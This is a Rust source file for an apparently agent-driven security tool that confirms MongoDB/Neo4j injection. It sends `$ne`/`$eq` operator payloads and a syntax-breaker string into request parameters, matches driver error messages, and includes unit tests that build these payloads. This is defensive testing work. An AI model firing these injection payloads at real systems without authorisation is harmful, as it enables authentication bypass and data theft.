//! Confirm NoSQL (MongoDB) /
//! Cypher (Neo4j) injection at a request parameter, where `sqli_probe` is blind
//! (Mongo throws no SQL error). Two signals: an operator differential
//! (`param[$ne]=<nonce>` vs `param[$eq]=<nonce>`) that the answers follow each time
//! it is asked, and a syntax-breaker that surfaces a driver parse error.

use std::sync::LazyLock;
use std::sync::PoisonError;
use std::time::Duration;

use regex::Regex;
use rever_tools_api::tool::{BoxFuture, Tool, ToolContext, ToolDef};
use rever_tools_api::utils::{ToolResult, err, ok};
use rever_tools_http::{RequestSpec, build_request_spec, restore_marker, send};
use serde_json::{Value, json};

use crate::answers::Rounds;
use crate::args::{text, validate};
use crate::common::{
    encode_uri_component, inject_json, inject_kv, is_json, query_has, random_nonce,
};
use crate::{pretty, schema};

const SEND_TIMEOUT: Duration = Duration::from_secs(15);

/// A breaker that upsets Mongo `$where`/JSON parsing and Cypher alike.
const BREAKER: &str = "'\"\\)}];//";

/// `base` with `value` in the place of `param`: as it is, or as the argument of the Mongo
/// operator `op`.
fn with_value(
    base: &RequestSpec,
    param: &str,
    op: Option<&str>,
    value: &str,
) -> Result<RequestSpec, String> {
    let mut sub = base.clone();
    let pair = match op {
        Some(op) => format!("{param}[{op}]={value}"),
        None => format!("{param}={}", encode_uri_component(value)),
    };
    if query_has(&sub.url, param) {
        let (path, query) = sub.url.split_once('?').unwrap_or((&sub.url, ""));
        sub.url = format!("{path}?{}", inject_kv(query, param, &pair));
    } else if is_json(&sub) {
        let value = match op {
            Some(op) => json!({ op: value }),
            None => json!(value),
        };
        sub.body = Some(inject_json(
            sub.body.as_deref().unwrap_or(""),
            param,
            value,
        )?);
    } else {
        sub.body = Some(inject_kv(sub.body.as_deref().unwrap_or(""), param, &pair));
    }
    Ok(sub)
}

/// NoSQL/Cypher driver error signatures that leak into a response body.
static NOSQL_ERROR_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(neo4j|cypher|Neo\.ClientError|Neo\.DatabaseError|mongoerror|mongoservererror|mongoparseerror|bsonerror|casterror|E11000|\$where|unexpected token.*json|invalid regular expression|unterminated)",
    )
    .expect("valid")
});

/// Largest char boundary `<= i` (and `<= len`), so a UTF-8 body is never split.
fn floor_boundary(s: &str, i: usize) -> usize {
    let mut i = i.min(s.len());
    while i > 0 && !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

/// Preview around the first driver-error match (−30/+60 bytes), else the body
/// head (0..120) — both clamped to char boundaries.
fn preview(body: &str) -> String {
    match NOSQL_ERROR_RE.find(body) {
        Some(m) => {
            let start = floor_boundary(body, m.start().saturating_sub(30));
            let end = floor_boundary(body, m.start() + 60);
            body[start..end].to_owned()
        }
        None => body[..floor_boundary(body, 120)].to_owned(),
    }
}

pub struct NosqliProbe;

impl Tool for NosqliProbe {
    fn def(&self) -> ToolDef {
        ToolDef::new(
            "nosqli_probe",
            "Confirm NoSQL (MongoDB) / Cypher (Neo4j) injection at a request parameter — use this, not sqli_probe, when the backend is Mongo/Neo4j (sqli_probe is SQL-error based and blind to them). Fires an operator differential (`param[$ne]=<nonce>` vs `param[$eq]=<nonce>`: the answers follow the operator only if the param reaches a query as an object — the `$ne` auth/filter-bypass class. When the two differ they are asked twice more, and only a difference that follows the operator every time counts: a new id or a time proves nothing) plus a syntax-breaker that surfaces a Neo4j/Cypher/Mongo parse error. At most 7 requests. Pass param=<field name>; the tool rewrites form, JSON, or query carriers itself. Login/search fields on a Mongo/Neo4j app are the classic carriers. A positive is auth-bypass / data-exfiltration class; record as critical.",
            schema(
                json!({
                    "requestId": { "type": "string" },
                    "param": {
                        "type": "string",
                        "description": "Field name that carries the value (e.g. \"username\") — the tool rewrites it for Mongo/Cypher injection"
                    },
                    "nonce": {
                        "type": "string",
                        "description": "Override the random nonce (test determinism)"
                    }
                }),
                &["requestId", "param"],
            ),
        )
    }

    fn call<'a>(&'a self, ctx: &'a ToolContext, args: Value) -> BoxFuture<'a, ToolResult> {
        Box::pin(async move {
            if let Err(refusal) = validate(&self.def(), &args) {
                return refusal;
            }
            let request_id = text(&args, "requestId").unwrap_or_default().to_owned();
            let param = text(&args, "param").unwrap_or_default().to_owned();
            let nonce = text(&args, "nonce")
                .map(str::to_owned)
                .unwrap_or_else(random_nonce);

            // Lock the store only long enough to build the spec; the sends below
            // must not hold it.
            let base = {
                let store = ctx.traffic.lock().unwrap_or_else(PoisonError::into_inner);
                match build_request_spec(&store, Some(&request_id), None) {
                    Ok(spec) => restore_marker(spec),
                    Err(error) => return err(error),
                }
            };

            if !query_has(&base.url, &param) && base.body.is_none() {
                return err(format!(
                    "no carrier for \"{param}\": the request has no query string and no body to inject into"
                ));
            }

            let mut results: Vec<Value> = Vec::new();
            let mut contexts: Vec<&str> = Vec::new();
            let breaker = match with_value(&base, &param, None, &format!("{nonce}{BREAKER}")) {
                Ok(breaker) => breaker,
                Err(error) => return err(error),
            };
            let out = send(&breaker, SEND_TIMEOUT).await;
            results.push(json!({
                "context": "error",
                "status": out.status,
                "preview": preview(&out.body),
            }));
            if NOSQL_ERROR_RE.is_match(&out.body) {
                contexts.push("error");
            }

            let mut rounds = Rounds::default();
            let mut nonces = vec![nonce];
            while let Some((pair, truth)) = rounds.next() {
                // New for each pair, so that no answer can be a copy of an earlier one.
                if nonces.len() == pair {
                    nonces.push(random_nonce());
                }
                let nonce = &nonces[pair];
                let op = if truth { "$ne" } else { "$eq" };
                let asked = match with_value(&base, &param, Some(op), nonce) {
                    Ok(asked) => asked,
                    Err(error) => return err(error),
                };
                let out = send(&asked, SEND_TIMEOUT).await;
                results.push(json!({
                    "context": if truth { "op-true" } else { "op-false" },
                    "status": out.status,
                    "preview": preview(&out.body),
                }));
                // An answer that repeats the operator follows it too, and did nothing with it.
                rounds.answered(truth, &[nonce, op], &out);
            }
            let difference = rounds.verdict();
            if difference.is_some() {
                contexts.push("operator");
            }

            let nosqli = !contexts.is_empty();
            let note = if nosqli {
                "NoSQL/Cypher injection confirmed (driver error signature and/or an answer that followed the operator three times) — auth-bypass / data-exfiltration class, record as critical."
            } else {
                "No driver error and no answer that follows the operator; the param likely does not reach a Mongo/Neo4j query as an object. (A bcrypt-gated login compares the password outside the query, so a null result here is expected there.)"
            };
            ok(pretty(&json!({
                "nosqli": nosqli,
                "contexts": contexts,
                // The place of the answer that followed the operator.
                "difference": difference,
                "note": note,
                "results": results,
            })))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn inject_kv_replaces_target_form_param_with_operator_clause() {
        assert_eq!(
            inject_kv("username=rtuser&password=x", "username", "username[$ne]=zz"),
            "username[$ne]=zz&password=x"
        );
    }

    #[test]
    fn inject_kv_also_replaces_existing_operator_notation() {
        assert_eq!(
            inject_kv("username[$eq]=a&password=x", "username", "username[$ne]=zz"),
            "username[$ne]=zz&password=x"
        );
    }

    #[test]
    fn inject_kv_appends_when_missing() {
        assert_eq!(
            inject_kv("password=x", "username", "username[$ne]=zz"),
            "password=x&username[$ne]=zz"
        );
    }

    #[test]
    fn inject_kv_leaves_other_params_sharing_prefix_untouched() {
        assert_eq!(
            inject_kv("user=a&username=b", "user", "user[$ne]=zz"),
            "user[$ne]=zz&username=b"
        );
    }

    #[test]
    fn inject_json_sets_target_key_to_operator_object() {
        let out = inject_json(
            "{\"username\":\"a\",\"password\":\"b\"}",
            "username",
            json!({"$ne":"zz"}),
        )
        .unwrap();
        assert_eq!(
            serde_json::from_str::<Value>(&out).unwrap(),
            json!({"username":{"$ne":"zz"},"password":"b"})
        );
    }

    #[test]
    fn inject_json_also_sets_scalar_breaker() {
        let out = inject_json("{\"username\":\"a\"}", "username", json!("zz'\"//")).unwrap();
        assert_eq!(
            serde_json::from_str::<Value>(&out).unwrap(),
            json!({"username":"zz'\"//"})
        );
    }

    #[test]
    fn nosql_error_re_matches_only_mongo_neo4j_driver_errors() {
        assert!(NOSQL_ERROR_RE.is_match("Neo.ClientError.Statement.SyntaxError"));
        assert!(NOSQL_ERROR_RE.is_match("MongoServerError: unknown operator: $where"));
        assert!(NOSQL_ERROR_RE.is_match("Invalid Cypher query near RETURN"));
        assert!(NOSQL_ERROR_RE.is_match("CastError: Cast to ObjectId failed"));
        assert!(!NOSQL_ERROR_RE.is_match("Invalid user or password"));
        assert!(!NOSQL_ERROR_RE.is_match("You have an error in your SQL syntax"));
    }
}
